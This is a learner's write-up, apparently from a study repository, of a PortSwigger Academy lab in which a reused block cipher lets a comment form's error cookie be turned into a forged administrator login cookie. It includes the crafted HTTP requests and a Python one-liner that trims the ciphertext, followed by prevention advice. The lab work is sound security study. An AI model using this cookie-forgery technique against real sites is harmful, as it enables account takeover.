# Lab 11 — Authentication bypass via encryption oracle

![Status: Solved](../../assets/badges/Status-Solved.svg)
![Platform: PortSwigger Academy](../../assets/badges/Platform-PortSwigger_Academy.svg)
![Category: Business Logic](../../assets/badges/Category-business-logic.svg)
![Difficulty: Practitioner](../../assets/badges/Difficulty-Practitioner.svg)

[Italiano](../../business-logic/11-authentication-bypass-via-encryption-oracle.md) · **English** · [Module index](README.md) · [Main index](../../README.en.md) · [Cheatsheet](../cheatsheets/)

| Field | Detail |
| :--- | :--- |
| **Status** | Solved (with video walkthrough) |
| **Difficulty** | Practitioner |
| **Time spent** | — |
| **Session note** | Solved following Rana Khalil's video due to missing block-cipher/padding fundamentals. Not reproducible solo right now, and I will not invest extra time given the low ROI for 2027 B2B SaaS/AI VDPs. Key takeaway kept: spotting at a glance when two separate values are encrypted with the same scheme. |
| **Tool** | Burp Suite Community (`Repeater`, `Decoder`) + Python 3 |
| **Class** | Encryption Oracle / Block Cipher Reuse (Business Logic) |

## Summary

The site used the same key and the same block cipher for the login cookie
(`stay-logged-in`) and for the message one (`notification`). With an email
made on purpose in the comment form you get the site to encrypt what you
want, cut off the first bytes of the fixed prefix and put the result in
`stay-logged-in`.

Solved with Rana Khalil's video walkthrough: right now I don't have the
applied cryptography basics to redo it on my own, and I choose not to put
more time into it because it's rare in modern SaaS (opaque server-side
sessions, signed JWTs or AES-GCM). I still take home the eye for noticing
when two different values are encrypted the same way.

## Mechanism & Attack

* **Observation:** After `URL-decode` and `Base64-decode`, both
  `notification` and `stay-logged-in` are opaque multiples of 16
  bytes with no integrity signature. The notification header
  reflects decrypted text prefixed by `Invalid email address: `
  (23 bytes).
* **Setup:** `Intercept OFF`, sign in with `Stay logged in`, submit
  a comment with an invalid email padded with 9 bytes (`xxxxxxxxx`)
  to align `administrator:<timestamp>` on a 32-byte boundary (two
  16-byte blocks).

```http
# 1. Encryption oracle (POST /post/comment -> Set-Cookie: notification)
POST /post/comment HTTP/2
Host: <lab-id>.web-security-academy.net
Cookie: session=<session-cookie>
Content-Type: application/x-www-form-urlencoded

csrf=<csrf-token>&postId=10&comment=test&name=test&email=xxxxxxxxxadministrator:<timestamp>

# 2. Strip first 32 raw bytes (NOT from the Base64 string)
# python3 -c 'import urllib.parse, base64;
# raw = base64.b64decode(urllib.parse.unquote("<notification-cookie>"));
# print(urllib.parse.quote(base64.b64encode(raw[32:]).decode(), safe=""))'

# 3. Swap authentication cookie and drop session
GET /my-account HTTP/2
Host: <lab-id>.web-security-academy.net
Cookie: stay-logged-in=<forged-stay-logged-in>
```

## Prevention & VDP Notes

- **Prevention:** use authenticated encryption (e.g. AES-GCM) or HMAC,
  different keys for different features and, if possible, sessions saved on
  the server.
- **VDP note:** don't waste time on AES padding/block cutting by hand; on
  real targets check in `Decoder` straight away if two tokens from different
  features have the same format, and whether they are only encoded,
  encrypted or signed.
